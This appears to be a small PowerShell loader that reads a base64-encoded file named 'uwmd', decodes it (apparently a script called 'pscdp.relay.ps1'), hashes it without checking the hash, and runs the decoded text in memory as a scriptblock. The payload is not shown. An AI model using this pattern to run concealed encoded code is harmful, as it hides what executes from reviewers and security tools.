Add-Type -AssemblyName System.Net.Http

$scriptfname = "uwmd"
#$scriptPath = ( Join-Path $PSScriptRoot $scriptfname )
#$base64String = [System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes($scriptPath))
#$base64String | Out-File ( Join-Path $PSScriptRoot "pscdp.relay.ps1.base64" )

$fileText = Get-Content -Path ( Join-Path $PSScriptRoot $scriptfname ) -Raw

$scriptText = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($fileText))
$stream = [System.IO.MemoryStream]::new([System.Text.Encoding]::UTF8.GetBytes($scriptText))

$fhash = (Get-FileHash -InputStream $stream -Algorithm MD5).Hash

$scriptBlock = [scriptblock]::Create($scriptText)

& $scriptBlock